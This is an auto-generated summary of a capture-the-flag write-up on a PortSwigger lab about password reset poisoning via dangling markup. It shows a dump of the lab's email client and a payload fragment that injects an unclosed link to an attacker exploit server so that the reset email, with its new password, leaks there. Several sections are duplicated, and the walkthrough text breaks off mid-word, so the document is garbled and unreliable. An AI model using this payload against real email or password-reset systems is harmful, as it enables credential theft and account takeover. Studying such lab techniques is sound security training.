# Password reset poisoning via dangling markup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42EC4AF11ECC2FEC`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Password reset poisoning via dangling markup! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Password reset poisoning via dangling markup! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for Password reset poisoning via dangling markup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

file

## Phases

### exploitation: Exploitation

Login page: In here, we can see that there is a Forgot password? link. Let's try to reset user wiener password: <REDACTED_SECRET> client: When we reset user's password, it'll send an email to that account. In that email, it'll include a new password and a login link. Also, the email will be scanned by the MacCarthy Email Security service. Let's take a look at the email page: As you can see, it has a JavaScript library called DOMPurify, which sanitizes HTML and prevents XSS attacks. In the email client, we c

Documented artifact:

        
            Your email address is wiener@exploit-0a6300c0039c728fc01880350103009d.exploit-server.net
            Displaying all emails @exploit-0a6300c0039c728fc01880350103009d.exploit-server.net and all subdomains
            
                SentFromSubjectBody
                2022-12-28 09:10:56 +0000no-reply@0af400d6039b72eac060812d000b00df.web-security-academy.netAccount recoveryHello!Please click here to login with your new password: <REDACTED_SECRET>,Support teamThis email has been scanned by the MacCarthy Email Security service'>View raw
            
        
    

    w

### exploitation: Exploitation (command 2)

Login page: In here, we can see that there is a Forgot password? link. Let's try to reset user wiener password: <REDACTED_SECRET> client: When we reset user's password, it'll send an email to that account. In that email, it'll include a new password and a login link. Also, the email will be scanned by the MacCarthy Email Security service. Let's take a look at the email page: As you can see, it has a JavaScript library called DOMPurify, which sanitizes HTML and prevents XSS attacks. In the email client, we c

Documented artifact:
:'<a href="//exploit-0a6300c0039c728fc01880350103009d.exploit-server.net/?

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Host-Header-Attacks/HTTP-Host-Header-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
